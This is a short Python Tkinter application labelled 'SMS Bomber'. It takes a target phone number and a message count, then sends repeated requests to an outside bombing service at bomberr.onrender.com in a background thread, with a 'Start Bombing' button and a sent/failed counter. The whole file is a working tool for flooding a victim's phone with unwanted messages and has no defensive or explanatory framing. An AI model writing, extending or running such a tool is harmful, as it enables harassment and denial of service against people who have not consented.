import requests
import tkinter as tk
from tkinter import messagebox, ttk
import threading
import time

# API Endpoint
API_URL = "https://bomberr.onrender.com/num="

# Function to send SMS
def send_sms(number, count, status_label):
    for i in range(count):
        try:
            url = f"{API_URL}{number}"
            response = requests.get(url, timeout=10)
            if response.status_code == 200:
                status_label.config(text=f"Sent: {i+1}/{count}")
            else:
                status_label.config(text=f"Failed: {i+1}/{count}")
            time.sleep(1)  # Avoid rate limit
        except Exception as e:
            status_label.config(text=f"Error: {e}")
            break
    status_label.config(text="Done ✅")

# GUI Function
def start_attack():
    number = entry_number.get()
    count = int(entry_count.get())
    status_label.config(text="Starting...")
    threading.Thread(target=send_sms, args=(number, count, status_label)).start()

# Main Window
root = tk.Tk()
root.title("SMS Bomber (GUI)")
root.geometry("400x300")

# Label
label = tk.Label(root, text="SMS Bomber Using API", font=("Arial", 14))
label.pack(pady=10)

# Number Input
tk.Label(root, text="Target Number (with country code):").pack()
entry_number = tk.Entry(root, width=30)
entry_number.pack(pady=5)

# Count Input
tk.Label(root, text="Number of SMS:").pack()
entry_count = tk.Entry(root, width=10)
entry_count.pack(pady=5)

# Button
btn = tk.Button(root, text="Start Bombing", command=start_attack, bg="red", fg="white")
btn.pack(pady=10)

# Status Label
status_label = tk.Label(root, text="Status: Idle", fg="blue")
status_label.pack(pady=10)

root.mainloop()